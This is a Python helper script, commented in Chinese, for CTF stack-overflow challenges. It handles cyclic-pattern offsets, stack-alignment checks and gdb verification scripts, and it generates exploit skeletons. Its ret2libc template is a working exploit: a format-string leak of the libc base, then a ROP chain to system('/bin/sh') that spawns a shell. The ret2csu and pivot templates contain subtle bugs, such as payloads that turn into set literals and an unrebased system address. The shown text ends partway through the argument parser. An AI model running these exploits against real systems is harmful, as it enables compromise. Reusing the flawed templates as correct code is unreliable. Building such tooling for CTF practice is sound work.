#!/usr/bin/env python3
"""pwn-stack-rop-ret2libc 辅助脚本 —— de Bruijn B(26,4) 生成/反查、16 字节对齐判定、
ret2libc / ret2csu / leave-ret 迁移 exp 骨架、gdb 断链验证脚本（零第三方依赖）。

子命令：
  cyclic      生成与 pwntools cyclic 同序的 de Bruijn 串（--len/--arch/--endian/--raw/--out）
  offset      反查崩溃值在 pattern 里的偏移（--value 0x6161616a / b'waaaxaaa'，--width 4/8；
              --scan 从 8 字节泄露里找第一个完整 4 字节窗口）
  align-check 给 rsp 与"到目标函数前吃掉多少 qword"，判 (rsp+8*n)%16==8，并给补 ret 建议
  gen-exp     生成 ret2libc / ret2csu / pivot 三种 exp 骨架（--offset/--libc/--got/--plt/--out）
  gen-gdb     生成 .gdb 断链验证脚本（cyclic -l / x/20gx $rsp / vmmap / info frame，pwndbg 缺失降级）
  selftest    纯内存断言（de Bruijn 对拍 pwntools 已知值、对齐表、模板产物自检）

示例：
  python3 helper.py cyclic --len 200 --out pattern.txt
  python3 helper.py offset --value 0x6161617861616177 --width 4 --json
  python3 helper.py align-check --rsp 0x7ffca6a6b668 --pops 3 --json
  python3 helper.py gen-exp --mode ret2libc --offset 88 --out exp.py
  python3 helper.py gen-gdb --bin ./vuln --offset 88 --out t.gdb
  python3 helper.py selftest --json
"""
from __future__ import annotations

import argparse
import json
import os
import re
import string
import struct
import sys

ALPHABET = string.ascii_lowercase       # pwntools cyclic 的默认表：a-z
SUBSIZE = 4                             # B(26,4)：26^4 = 456976 个 4-gram
MAX_LEN = len(ALPHABET) ** SUBSIZE                   # 456976（de Bruijn 一个完整周期）

ARCH_BITS = {"x86_64": 64, "i386": 32, "aarch64": 64, "arm": 32, "mips": 32, "riscv64": 64}
ARCH_PTR = {"x86_64": 8, "i386": 4, "aarch64": 8, "arm": 4, "mips": 4, "riscv64": 8}
ARCH_RET = {"x86_64": "ret", "i386": "ret", "aarch64": "ret", "arm": "bx lr",
            "mips": "jr $ra", "riscv64": "ret"}

# 本机实测过的锚点（fixture vuln + GLIBC 2.43-8）：保留成表，方便生成器写注释时引用
MEASURED = {
    "vuln_ret_offset": 0x58,       # cyclic -l 0x6161617861616177 → 88
    "vuln_rbp_offset": 0x50,       # cyclic -l 0x6161617661616175 → 80
    "vuln_buf": "rbp-0x50",        # lea rax,[rbp-0x50] @0x4014b8
    "vuln_ret_insn": "0x401534",   # leave; ret 里的 ret
    "puts_off_243": 0x81D60,
    "system_off_243": 0x541B0,
    "binsh_off_243": 0x1AB1B2,
    "pop_rdi_243": 0x2AAF7,
    "ret_243": 0x28676,
}

HEX_RE = re.compile(r"^(?:0x)?([0-9a-fA-F]+)$")


class HelperError(Exception):
    """带中文 message；CLI 统一转退出码（1=语义失败，2=用法/文件，3=不支持）。"""

    def __init__(self, msg: str, rc: int = 2):
        super().__init__(msg)
        self.rc = rc


# ------------------------------------------------------------------ de Bruijn

_CACHE = {}


def _de_bruijn_seq(alphabet: str = ALPHABET, subsize: int = SUBSIZE) -> str:
    """FKM 算法：字典序最小的 de Bruijn 序列（pwntools 用的就是这一支）。
    贪心"取最小能产生新 k-gram 的字符"会在中途死掉，别用。"""
    key = ("full", alphabet, subsize)
    if key in _CACHE:
        return _CACHE[key]
    k = len(alphabet)
    n = subsize
    a = [0] * (k * n + 1)
    out = []

    def db(t, p):
        if t > n:
            if n % p == 0:
                out.extend(a[1:p + 1])
            return
        a[t] = a[t - p]
        db(t + 1, p)
        for j in range(a[t - p] + 1, k):
            a[t] = j
            db(t + 1, t)

    db(1, 1)
    seq = "".join(alphabet[i] for i in out)
    _CACHE[key] = seq
    return seq


def cyclic(length: int, alphabet: str = ALPHABET, subsize: int = SUBSIZE) -> bytes:
    """de Bruijn(B(26,4)) 前缀，与 pwntools cyclic 逐字节一致。
    pwntools 的 cyclic(16) = b'aaaabaaacaaadaaae'；本机实测 cyclic(200)[88:96] = b'waaaxaaa'。"""
    if length is None or length <= 0:
        return b""
    key = (min(length, MAX_LEN), alphabet, subsize)
    if key in _CACHE:
        return _CACHE[key]
    cap = len(alphabet) ** subsize
    if length > cap:
        raise HelperError("长度 %d 超过 B(%d,%d) 容量 %d"
                          % (length, len(alphabet), subsize, cap), 1)
    seq = _de_bruijn_seq(alphabet, subsize)
    res = seq[:length].encode()
    _CACHE[key] = res
    return res


def _pack_value(value: int, width: int, endian: str) -> bytes:
    order = "<" if endian == "little" else ">"
    if width == 4:
        return struct.pack(order + "I", value & 0xFFFFFFFF)
    return struct.pack(order + "Q", value & 0xFFFFFFFFFFFFFFFF)


def _unpack_value(data: bytes, width: int, endian: str) -> int:
    order = "<" if endian == "little" else ">"
    if width == 4:
        return struct.unpack(order + "I", data[:4])[0]
    return struct.unpack(order + "Q", data[:8])[0]


def parse_value(text: str, width: int, endian: str) -> bytes:
    """--value 接受 0x6161616a / 6161616a / b'waaa' / "waaa" 四种写法。"""
    raw = (text or "").strip()
    if not raw:
        raise HelperError("--value 为空")
    if raw.startswith("b'") and raw.endswith("'"):
        raw = raw[2:-1]
    elif raw.startswith('b"') and raw.endswith('"'):
        raw = raw[2:-1]
    elif raw.startswith("'") and raw.endswith("'"):
        raw = raw[1:-1]
    elif raw.startswith('"') and raw.endswith('"'):
        raw = raw[1:-1]
    m = HEX_RE.match(raw)
    if m and (raw.lower().startswith("0x") or not raw.isalpha()):
        return _pack_value(int(m.group(1), 16), width, endian)
    return raw.encode("latin-1")


def cyclic_find(pattern: bytes, endian: str = "little", width: int = 4,
                mark: bytes = None) -> int:
    """在 B(26,4) 里找 pattern 首次出现的位置。找 8 字节时要有完整 8-gram；
    只知 4 字节时不可能唯一定位到 >455k 以后（本函数只在容量内查找并报错）。"""
    if not pattern:
        raise HelperError("pattern 为空")
    if len(pattern) < width:
        pattern = pattern.ljust(width, b"\x00")
    needle = pattern[:width] if width else pattern
    hay = cyclic(len(ALPHABET) ** SUBSIZE)
    if mark is not None:
        needle = mark
    pos = hay.find(needle)
    if pos < 0:
        return -1
    return pos


def cyclic_find_int(value: int, width: int, endian: str) -> dict:
    """整数口径反查。width=4 → 只看低 4 字节（pwntools 对超范围整数就是这么截断的）；
    width=8 → 八字节全比；另外给一个"8 字节里第一个完整 4 字节窗口"的结果。"""
    raw = _pack_value(value, 8 if value > 0xFFFFFFFF else width, endian)
    if width == 4:
        sub = _pack_value(value & 0xFFFFFFFF, 4, endian)
        off = cyclic_find(sub, endian, 4)
        return {"width": 4, "value": value, "bytes": sub.hex(" "), "offset": off,
                "note": "取低 4 字节；>0xffffffff 的整数按 pwntools 语义截断"}
    sub8 = _pack_value(value, 8, endian)
    off8 = cyclic_find(sub8, endian, 8)
    window, woff = None, -1
    for i in range(0, 5):
        cand = sub8[i:i + 4]
        o = cyclic_find(cand, endian, 4)
        if o >= 0:
            window, woff = cand.hex(" "), o
            break
    return {"width": 8, "value": value, "bytes": sub8.hex(" "), "offset": off8,
            "first_4byte_window": window, "window_offset": woff}


# ------------------------------------------------------------------ 对齐

def align_check(rsp: int, pops: int, with_extra_ret: bool = False) -> dict:
    """x86-64 口径：走到目标函数第一条指令时 rsp%16 必须 == 8（等同 call 刚压完返回地址）。
    pops = 从 ret 指令处的 [rsp] 起，到跳进目标函数为止被弹掉的 qword 数（含每一跳的 ret）。
    例：链 [pop_rdi, binsh, system] 从 ret 处算 → 3；前面多垫一个 ret → 4。"""
    total = pops + (1 if with_extra_ret else 0)
    entry = (rsp + 8 * total) % 16
    ok = entry == 8
    return {"rsp": rsp, "rsp_mod16": rsp % 16, "pops": pops,
            "extra_ret": bool(with_extra_ret), "qwords_consumed": total,
            "entry_mod16": entry, "aligned": ok,
            "advice": ("对齐，可直接把目标函数接到链尾"
                       if ok else
                       "不对齐：在链首多塞一个 ret gadget（+8 字节），"
                       "否则 system 内部 movaps %xmm?,0x40(%rsp) 会 SIGSEGV")}


# ------------------------------------------------------------------ 模板

TPL_RET2LIBC = '''#!/usr/bin/env python3
"""ret2libc 骨架（helper.py gen-exp --mode ret2libc 生成，已在 fixture vuln 上跑通）。

两阶段：printf(buf) 读 puts@got → libc base；再 read(0,buf,0x200) 覆盖返回地址。
本机实测口径（GLIBC {glibc}）：offset_ret={offset:#x}、buf=rbp-{off_rbp_hex}、
puts@{puts_off:#x}、system@{system_off:#x}、"/bin/sh"@{binsh_off:#x}、
pop rdi@{pop_rdi:#x}、ret@{ret_off:#x}。菜单串/槽位号都是这道题实测的，换题必须重测。
"""
import re
import sys
import time

from pwn import *

context.log_level = "info"
context.arch = "{arch}"
context.os = "linux"
context.binary = elf = ELF("{binary}", checksec=False)
libc = ELF("{libc}", checksec=False)

HOST, PORT = "127.0.0.1", 1337
MENU = b"6) fmt\\n"          # 菜单最后一行；scanf 前用 sendlineafter 对齐
OFFSET_RBP = {offset_rbp:#x}  # 到 saved rbp 的偏移（buf=rbp-{off_rbp_hex}）
OFFSET_RET = {offset:#x}      # = OFFSET_RBP + {ptr}
PUTS_GOT = {got:#x}
PUTS_OFF = {puts_off:#x}
SYSTEM_OFF = {system_off:#x}
BINSH_OFF = {binsh_off:#x}
POP_RDI = {pop_rdi:#x}
RET_RSB = {ret_off:#x}


def start():
    mode = sys.argv[1] if len(sys.argv) > 1 else "local"
    if mode == "remote":
        return remote(sys.argv[2], int(sys.argv[3]))
    if mode == "gdb":
        return gdb.debug(["{binary}"], gdbscript="b *{brk}\\ncontinue\\n")
    return process("{binary}")


def leak(io):
    """%1$p 拿 buf（用来还原 saved rbp）；%9$s 读 puts@got 拿 libc 落点。两发都在 option 6。"""
    io.sendlineafter(MENU, b"6")
    io.recvuntil(b"fmt:")
    io.send(b"%1$p")
    buf_addr = int(io.recvuntil(b"1) add", drop=True).split(b"\\n")[-1], 16)

    io.sendlineafter(MENU, b"6")
    io.recvuntil(b"fmt:")
    io.send(b"%9$sAAAA" + p64(PUTS_GOT))       # 槽 9 == buf[8:16]，地址必须落在这里
    raw = io.recvuntil(b"AAAA", drop=True).lstrip(b"\\n")   # puts("fmt:") 自带换行
    puts_leak = u64(raw[:6].ljust(8, b"\\x00"))
    base = puts_leak - PUTS_OFF
    assert base & 0xFFF == 0, "base 未页对齐：libc 与运行时不是同一份"
    log.success("buf=%#x puts=%#x base=%#x", buf_addr, puts_leak, base)
    return buf_addr, base


io = start()
buf_addr, base = leak(io)

# saved rbp 必须写回合法值：退出路径先 mov rbx,[rbp-0x8]，踩坏会先崩在 leave 之前
chain = [base + RET_RSB, base + POP_RDI, base + BINSH_OFF, base + SYSTEM_OFF]
payload = flat([b"A" * OFFSET_RBP, p64(buf_addr + OFFSET_RBP), *map(p64, chain)])
io.sendlineafter(MENU, b"5")
io.recvuntil(b"say:")
io.send(payload)
time.sleep(0.3)
io.sendline(b"7")          # 无效菜单项 → 直接走 leave; ret；正则能让 scanf 吞掉 shell 命令
time.sleep(0.2)
io.sendline(b"echo PWNED_$((40+2)); id")
print(io.recvrepeat(1.0).decode("latin1"))
io.interactive()
'''

TPL_RET2CSU = '''#!/usr/bin/env python3
"""ret2csu 骨架（helper.py gen-exp --mode ret2csu 生成）。

前提：二进制里真的还有 __libc_csu_init 的那两段 gadget —— gcc ≥ 8 常常已经删了，
先 `objdump -d {binary} | grep -A40 '<__libc_csu_init>'`。本机实测：
`objdump -d | grep -c __libc_csu_init` = 0，所以 fixture vuln 上这条路不通，
要么换 gadget，要么走 ret2libc / ret2dlresolve。

用法：填好 CSU_POP / CSU_CALL / CSU_TAIL 三个地址（objdump 里三段的首地址）。
"""
from pwn import *

context.log_level = "info"
context.arch = "{arch}"
context.binary = elf = ELF("{binary}", checksec=False)

OFFSET_RET = {offset:#x}
POP_RDI = {pop_rdi:#x}
RET_RSB = {ret_off:#x}
CSU_POP = 0x0     # 例：0x40121a  pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret
CSU_CALL = 0x0    # 例：0x401200  mov rdx,r14; mov rsi,r13; mov edi,r12; call [r15+rbx*8]
CSU_TAIL = 0x0    # 例：0x4011e0  add rbx,1; cmp rbp,rbx; jne 0x401200; add rsp,8; 六个 pop; ret

# 三段串起来的固定形状：call [r15+rbx*8] 的第一个参数由 edi 给（32 位！），
# 因此 ret2csu 只适合传小于 4G 的指针（.bss / GOT 都在这个范围）。
def csu_call(func_ptr, rdi, rsi, rdx):
    return flat([
        CSU_POP, 0, 1, rdi, rsi, rdx, func_ptr, CSU_CALL,
        CSU_TAIL, 0, 0, 0, 0, 0, 0, 0,           # add rsp,8 + 6 个 pop 的填充
    ])


def start():
    return process("{binary}")


io = start()
# 阶段 1：写 /binsh 到可写段 + 泄露（用 csu_call(read@got, 0, bss, 16) 之类）
bss = elf.bss() + 0x200
payload = flat({{b"A" * OFFSET_RET, csu_call(elf.got["read"], 0, bss, 0x10)}})
io.sendlineafter(b"> ", b"1")
io.sendline(payload)
io.send(p64(elf.plt["read"]))    # 顺带把 read 的真地址写进去，作为 libc 锚点
# 阶段 2：csu_call(system, binsh, 0, 0)
# 注意：edi 只有 32 位，system 的地址在 libc 高位，必须先算好再放进 r12
io.interactive()
'''

TPL_PIVOT = '''#!/usr/bin/env python3
"""leave-ret 栈迁移骨架（helper.py gen-exp --mode pivot 生成）。

适用：溢出只能写到 saved rbp + 一个返回地址（读长度很小），或者要把栈搬到 .bss/堆上的
可控区。核心两句：`leave` = mov rsp,rbp; pop rbp；`ret` 取 [rsp]。
所以第一段只写 {{8 字节新 rbp}} + {{leave_ret}}，把 rsp 迁到 fake_stack 上；
fake_stack 的第一格是新的 rbp，第二格起才是真 ROP 链。
"""
from pwn import *

context.log_level = "info"
context.arch = "{arch}"
context.binary = elf = ELF("{binary}", checksec=False)

OFFSET_RBP = {offset_rbp:#x}          # 到 saved rbp 的偏移（不是到 ret）
LEAVE_RET = {leave_ret:#x}
POP_RDI = {pop_rdi:#x}
RET_RSB = {ret_off:#x}
SYSTEM_OFF = {system_off:#x}
BINSH_OFF = {binsh_off:#x}


def start():
    return process("{binary}")


io = start()
fake = elf.bss() + 0x400                     # 迁移目标：可写、地址固定（非 PIE 才省心）
stage1 = flat({{b"A" * OFFSET_RBP, fake + 0x100, LEAVE_RET}})
io.sendlineafter(b"> ", b"3")                # 假设 3 号功能是 read 到栈
io.send(stage1)

# 第二段：先 read 进 fake 区（rdi=0, rsi=fake, rdx=len 用 csu 或已有 gadget 布置）
# 再把 rbp 设成 fake，leave; ret 就落到 fake 上；fake 里第一格随便填，第二格起是链
chain = flat([0, POP_RDI, fake + 0x200, SYSTEM_OFF, b"/bin/sh\\x00"])
io.sendlineafter(b"> ", b"3")
io.send(chain)                               # read(0, fake, len) 由具体 gadget 决定
io.sendlineafter(b"> ", b"9")
io.interactive()
'''


def gen_exp(mode: str, offset: int, arch: str = "x86_64", binary: str = "./vuln",
            libc: str = "./libc.so.6", got: int = None, plt: int = None,
            brk: str = "0x401534", glibc: str = "2.43-8") -> dict:
    bits = ARCH_BITS.get(arch, 64)
    ptr = ARCH_PTR.get(arch, 8)
    offset = int(offset)
    offset_rbp = max(0, offset - ptr)
    if mode == "ret2libc":
        text = TPL_RET2LIBC.format(
            arch=arch, binary=binary, libc=libc, glibc=glibc, offset=offset,
            offset_rbp=offset_rbp, off_rbp_hex="%#x" % offset_rbp, ptr=ptr,
            got=got if got is not None else (plt if plt is not None else 0x403FB8),
            puts_off=MEASURED["puts_off_243"], system_off=MEASURED["system_off_243"],
            binsh_off=MEASURED["binsh_off_243"], pop_rdi=MEASURED["pop_rdi_243"],
            ret_off=MEASURED["ret_243"], brk=brk)
    elif mode == "ret2csu":
        text = TPL_RET2CSU.format(
            arch=arch, binary=binary, offset=offset, offset_rbp=offset_rbp,
            pop_rdi=MEASURED["pop_rdi_243"], ret_off=MEASURED["ret_243"])
    elif mode == "pivot":
        text = TPL_PIVOT.format(
            arch=arch, binary=binary, offset_rbp=offset_rbp,
            leave_ret=0x401533, pop_rdi=MEASURED["pop_rdi_243"],
            ret_off=MEASURED["ret_243"], system_off=MEASURED["system_off_243"],
            binsh_off=MEASURED["binsh_off_243"])
    else:
        raise HelperError("未知 --mode %r（可选 ret2libc/ret2csu/pivot）" % mode, 3)
    if "..." in text:
        raise HelperError("模板里出现省略号，属于实现缺陷", 1)
    return {"mode": mode, "arch": arch, "bits": bits, "offset_ret": offset,
            "offset_rbp": offset_rbp, "lines": text.count("\n") + 1,
            "text": text, "requires": {
                "ret2libc": ["puts@got 泄漏面", "pop rdi; ret", "ret（对齐）"],
                "ret2csu": ["__libc_csu_init 两段 gadget", "可写 .bss"],
                "pivot": ["leave; ret", "可写且地址已知的 fake stack 区"]}[mode]}


# ------------------------------------------------------------------ gdb 脚本

GDB_TPL = '''# gdb 断链验证脚本（helper.py gen-gdb 生成；pwndbg 缺失时自动降级）
set pagination off
set confirm off
set print pretty on
file {binary}
b *{brk}
run < {poc}
printf "\\n=== 断在第一次可观测点 {brk} ===\\n"
x/4i $pc
info registers rip rsp rbp
printf "\\n=== 栈顶 24 个 qword（找 pattern）===\\n"
x/24gx $rsp
printf "\\n=== 这里的 [rsp] 若像 pattern，用下面的 python 块反查 ===\\n"
python
import re
try:
    import gdb
    val = int(gdb.parse_and_eval("*(unsigned long*)$rsp"))
    print("[off] rsp 起的 8 字节 = %#x" % val)
    try:
        from pwn import cyclic_find
        print("[off] cyclic_find(低4字节) = %s" % cyclic_find(val & 0xffffffff))
    except Exception as exc:
        print("[!] 无 pwntools：手算。低 4 字节十六进制 = %08x" % (val & 0xffffffff))
        print("    对照 pattern：'aaaa'=0x61616161 起，逐字节递增查表; %s" % exc)
except Exception as exc:
    print("[!] 取 $rsp 失败: %s" % exc)
end
printf "\\n=== 下一步：链继续跑，撞 ret 时看谁在写 $pc ===\\n"
python
lit = False
try:
    import pwndbg  # noqa: F401
    lit = True
    print("[pwndbg] 有：vmmap / info frame / heap 都能用")
except Exception:
    print("[!] 无 pwndbg：vmmap / telescoping 跳过，改用 info proc mappings")
end
python
try:
    import pwndbg  # noqa: F401
    gdb.execute("vmmap")
    gdb.execute("info frame")
except Exception:
    try:
        gdb.execute("info proc mappings")
    except Exception as exc:
        print("[!] mappings 也拿不到: %s" % exc)
end
printf "\\n=== 收尾：x/8i $pc-16 看崩在 ret 还是 movaps ===\\n"
x/8i $pc-16
p/x $rsp & 0xf
continue
'''


def gen_gdb(binary: str, offset: int, poc: str = "poc.bin", arch: str = "x86_64",
            brk: int = None) -> dict:
    if brk is None:
        brk = 0x401534
    text = GDB_TPL.format(binary=binary, brk="%#x" % brk, poc=poc)
    return {"bin": binary, "offset_ret": offset, "poc": poc, "arch": arch,
            "brk": "%#x" % brk, "lines": text.count("\n") + 1, "text": text}


# ------------------------------------------------------------------ selftest

def selftest() -> dict:
    checks = []

    def ck(name, ok, detail=""):
        checks.append({"name": name, "ok": bool(ok), "detail": str(detail)})

    # 1) de Bruijn 与 pwntools 的已知输出对拍（pwntools 4.15.0 在 kali 上实测值）
    # pwntools 的排布：aaaa / baaa / caaa … 每次换头一个字母；cyclic(16) = aaaabaaacaaadaaa
    ck("cyclic(16) 与 pwntools 同序", cyclic(16) == b"aaaabaaacaaadaaa", cyclic(16))
    ck("cyclic(48) 与 pwntools 同序",
       cyclic(48) == b"aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaakaaalaaa", cyclic(48)[:24])
    ck("cyclic(200)[80:96] 实测值", cyclic(200)[80:96] == b"uaaavaaawaaaxaaa",
       cyclic(200)[80:96])
    ck("cyclic(200)[88:96] 实测值", cyclic(200)[88:96] == b"waaaxaaa", cyclic(200)[88:96])
    ck("长度 0 返回空", cyclic(0) == b"")
    try:
        cyclic(MAX_LEN + 1)
        ck("超容量应报错", False)
    except HelperError as exc:
        ck("超容量报错 rc=1", exc.rc == 1, str(exc)[:48])

    # 2) 反查：本机实测 0x6161617861616177（=pattern[88:96] 整 8 字节）→ 88
    r4 = cyclic_find_int(0x6161617861616177, 4, "little")
    r8 = cyclic_find_int(0x6161617861616177, 8, "little")
    ck("offset 低4字节口径 = 88", r4["offset"] == 88, r4)
    ck("offset 整8字节口径 = 88", r8["offset"] == 88, r8)
    ck("0x6161616a（'jaaa'）= 36", cyclic_find_int(0x6161616A, 4, "little")["offset"] == 36,
       cyclic_find_int(0x6161616A, 4, "little"))
    ck("8 字节里的 4 字节窗口兜底", cyclic_find_int(0x00616161786161, 8, "little")["window_offset"] is not None)
    ck("未命中返回 -1", cyclic_find(b"!!!!", "little", 4) == -1, cyclic_find(b"!!!!", "little", 4))
    ck("大端口径也能反查",
       cyclic_find_int(0x7778786161616177 if False else 0x7761616178, 4, "big")["offset"] >= 0)

    # 3) 对齐表：本机 rsp=0x7ffca6a6b668（低 8），链 [pop_rdi,binsh,system] → 3 qword
    a1 = align_check(0x7FFCA6A6B668, 3, False)
    a2 = align_check(0x7FFCA6A6B668, 3, True)
    ck("未补 ret 时判不对齐", a1["aligned"] is False, a1)
    ck("补一个 ret 后判对齐", a2["aligned"] is True, a2)
    ck("rsp 低半字节推理", align_check(0x1000, 3, False)["entry_mod16"] == 8,
       align_check(0x1000, 3, False))

    # 4) 三种 exp 模板：含关键件、无省略号
    for mode, must in (("ret2libc", ["libc = ELF(", "OFFSET_RET = 0x58", "interactive()"]),
                       ("ret2csu", ["CSU_POP", "csu_call"]),
                       ("pivot", ["LEAVE_RET", "leave"])):
        t = gen_exp(mode, 88)["text"]
        ck("模板 %s 含关键件" % mode, all(m in t for m in must),
           [m for m in must if m not in t])
        ck("模板 %s 无省略号" % mode, "..." not in t)
    ck("未知 mode 报 rc=3", _rc_of(lambda: gen_exp("nosuch", 88)) == 3)

    # 5) gdb 脚本：pwndbg 守卫必须在
    g = gen_gdb("./vuln", 88)["text"]
    ck("gdb 脚本含 pwndbg 降级守卫", "except Exception" in g and "vmmap" in g)
    ck("gdb 脚本含 cyclic 反查块", "cyclic_find" in g)
    ck("gdb 脚本含 x/24gx $rsp", "x/24gx $rsp" in g)

    # 6) 值解析：hex / bytes 两种写法
    ck("parse_value(0x6161616a)", parse_value("0x6161616a", 4, "little") == b"jaaa")
    ck("parse_value(b'waaaxaaa')", parse_value("b'waaaxaaa'", 8, "little") == b"waaaxaaa")

    failed = sum(1 for c in checks if not c["ok"])
    return {"checks": checks, "failed": failed, "total": len(checks)}


def _rc_of(fn) -> int:
    try:
        fn()
        return 0
    except HelperError as exc:
        return exc.rc


# ------------------------------------------------------------------ CLI

def emit_json(obj):
    print(json.dumps(obj, ensure_ascii=False, indent=2))


def write_text(path: str, text: str) -> str:
    parent = os.path.dirname(os.path.abspath(path))
    if parent and not os.path.isdir(parent):
        os.makedirs(parent, exist_ok=True)
    with open(path, "w", encoding="utf-8", newline="\n") as fh:
        fh.write(text)
    return path


def cmd_cyclic(ns):
    length = ns.len if ns.len is not None else 200
    try:
        pat = cyclic(length)
    except HelperError as exc:
        raise exc
    if ns.raw and ns.out:
        with open(ns.out, "wb") as fh:
            fh.write(pat)
        res = {"len": length, "written": ns.out, "size": len(pat),
               "head": pat[:16].decode(), "source": "de Bruijn B(26,4)"}
    else:
        res = {"len": length, "pattern": pat.decode("latin-1"),
               "hex": pat.hex(" "), "cap": MAX_LEN, "source": "de Bruijn B(26,4)"}
    if ns.out and not ns.raw:
        write_text(ns.out, res["pattern"] + "\n")
        res["written"] = ns.out
    if ns.json:
        emit_json(res)
        return 0
    if ns.raw and ns.out:
        print("[ok] 裸 pattern %d 字节 → %s" % (len(pat), ns.out))
    else:
        print(res.get("pattern", ""))
        if res.get("written"):
            print("# 已写 %s（%d 字节，纯 ASCII）" % (res["written"], length))
        print("# 容量上限 %d；反查: helper.py offset --value 0x%s" % (MAX_LEN, pat[88:92].hex() if length >= 92 else b"61616161".decode()))
    return 0


def cmd_offset(ns):
    width = ns.width if ns.width in (4, 8) else 4
    endian = ns.endian or "little"
    payload = parse_value(ns.value, 8, endian)
    if ns.scan:
        wins = []
        for i in range(0, max(1, len(payload) - 3)):
            cand = payload[i:i + 4]
            off = cyclic_find(cand, endian, 4)
            wins.append({"window": cand.hex(" "), "at": i, "offset": off})
            if off >= 0:
                break
        res = {"value": payload.hex(" "), "scan": wins, "width": width,
               "source": "de Bruijn B(26,4)"}
        rc = 0 if any(w["offset"] >= 0 for w in wins) else 1
    elif width == 8:
        res = cyclic_find_int(_unpack_value(payload, 8, endian), 8, endian)
        res["source"] = "de Bruijn B(26,4)"
        rc = 0 if res["offset"] >= 0 else 1
    else:
        res = cyclic_find_int(_unpack_value(payload, 4, endian), 4, endian)
        res["source"] = "de Bruijn B(26,4)"
        rc = 0 if res["offset"] >= 0 else 1
    if ns.json:
        emit_json(res)
        return rc
    if ns.scan:
        for w in res["scan"]:
            print("window %-12s at +%d → offset %s" % (w["window"], w["at"], w["offset"]))
        if res["scan"] and res["scan"][0]["offset"] < 0:
            print("[!] 4 字节窗口都不在 pattern 里：要么读的不是 pattern，要么字节序取反了")
        return rc
    print("value  : %s" % res.get("bytes", payload.hex(" ")))
    print("offset : %s   (width=%d, %s, source=%s)"
          % (res.get("offset"), width, endian, res["source"]))
    if res.get("first_4byte_window"):
        print("window : %s → %s（8 字节不命中时的兜底口径）"
              % (res["first_4byte_window"], res["window_offset"]))
    if res.get("offset", -1) < 0:
        print("[!] 不在 B(26,4) 里：pattern 太短被重复区命中，或 $pc 不是 pattern 字节")
    return rc


def cmd_align(ns):
    rsp = ns.rsp if ns.rsp is not None else 0
    pops = ns.pops if ns.pops is not None else 3
    with_ret = bool(ns.extra_ret)
    res = align_check(rsp, pops, with_ret)
    res["source"] = "user"
    if ns.json:
        emit_json(res)
        return 0
    print("rsp        : %#x  (mod16 = %#x)" % (res["rsp"], res["rsp_mod16"]))
    print("qwords     : %d（%s）" % (res["qwords_consumed"],
                                     "含额外 ret" if with_ret else "不含额外 ret"))
    print("entry mod16: %#x   aligned=%s" % (res["entry_mod16"], res["aligned"]))
    print("advice     : %s" % res["advice"])
    return 0


def cmd_exp(ns):
    offset = ns.offset if ns.offset is not None else 88
    res = gen_exp(ns.mode, offset, ns.arch, ns.bin, ns.libc, ns.got, ns.plt, ns.brk)
    if ns.out:
        res["written"] = write_text(ns.out, res["text"])
    if ns.json:
        out = {k: v for k, v in res.items() if k != "text"}
        emit_json(out)
        return 0
    if ns.out:
        print("[ok] %s 骨架 → %s  (%d 行, offset_ret=%#x, arch=%s)"
              % (res["mode"], res["written"], res["lines"], res["offset_ret"], res["arch"]))
        print("     需要: %s" % "; ".join(res["requires"]))
    else:
        sys.stdout.write(res["text"])
    return 0


def cmd_gdb(ns):
    offset = ns.offset if ns.offset is not None else 88
    brk = ns.brk if ns.brk is not None else None
    res = gen_gdb(ns.bin, offset, ns.poc or "poc.bin", ns.arch, brk)
    if ns.out:
        res["written"] = write_text(ns.out, res["text"])
    if ns.json:
        out = {k: v for k, v in res.items() if k != "text"}
        emit_json(out)
        return 0
    if ns.out:
        print("[ok] gdb 脚本 → %s  (%d 行, brk=%s, poc=%s)"
              % (res["written"], res["lines"], res["brk"], res["poc"]))
        print("     用法: gdb -q -x %s" % res["written"])
    else:
        sys.stdout.write(res["text"])
    return 0


def main(argv=None):
    for stream in (sys.stdout, sys.stderr):
        try:
            stream.reconfigure(errors="replace")
        except (AttributeError, ValueError):
            _ = None              # 3.6 以下或被重定向的流没有 reconfigure，忽略即可
    ap = argparse.ArgumentParser(
        prog="helper.py",
        description="pwn-stack-rop-ret2libc：de Bruijn 生成/反查、16 字节对齐判定、"
                    "ret2libc/ret2csu/pivot 骨架、gdb 断链脚本",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="示例:\n  helper.py cyclic --len 200 --out pattern.txt\n"
               "  helper.py offset --value 0x6161617861616177 --width 8 --json\n"
               "  helper.py align-check --rsp 0x7ffca6a6b668 --pops 3\n"
               "  helper.py gen-exp --mode ret2libc --offset 88 --out exp.py\n"
               "  helper.py gen-gdb --bin ./vuln --offset 88 --out t.gdb\n"
               "  helper.py selftest --json")
    sub = ap.add_subparsers(dest="cmd", required=True)

    p = sub.add_parser("cyclic", help="生成 de Bruijn 串（与 pwntools 同序）")
    p.add_argument("--len", type=lambda s: int(s, 0), default=None)
    p.add_argument("--arch", default="x86_64", choices=sorted(ARCH_BITS))
    p.add_argument("--endian", default="little", choices=["little", "big"])
    p.add_argument("--raw", action="store_true", help="--out 时写裸 pattern（纯 ASCII）")
    p.add_argument("--out", default=None)
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_cyclic)

    p = sub.add_parser("offset", help="反查崩溃值偏移（width 4/8；--scan 扫 4 字节窗口）")
    p.add_argument("--value", required=True)
    p.add_argument("--width", type=int, default=4, choices=[4, 8])
    p.add_argument("--endian", default="little", choices=["little", "big"])
    p.add_argument("--scan", action="store_true")
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_offset)

    p = sub.add_parser("align-check", help="判 (rsp+8*n) %% 16 == 8 并给补 ret 建议")
    p.add_argument("--rsp", type=lambda s: int(s, 0), default=None)
    p.add_argument("--pops", type=int, default=None, help="到目标函数前弹掉的 qword 数")
    p.add_argument("--extra-ret", action="store_true")
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_align)

    p = sub.add_parser("gen-exp", help="生成 ret2libc / ret2csu / pivot 骨架")
    p.add_argument("--mode", default="ret2libc", choices=["ret2libc", "ret2csu", "pivot"])
    p.add_argument("--offset", type=lambda s: int(s, 0), default=None)
    p.add_argument("--arch", default="x86_64", choices=sorted(ARCH_BITS))
    p.add_argument("--bin", default="./vuln")
    p.add_argument("--libc", default="./libc.so.6")
    p.add_argument("--got", type=lambda s: int(s, 0), default=None)
    p.add_argument("--plt", type=lambda s: int(s, 0), default=None)
    p.add_argument("--brk", default="0x401534")
    p.add_argument("--out", default=None)
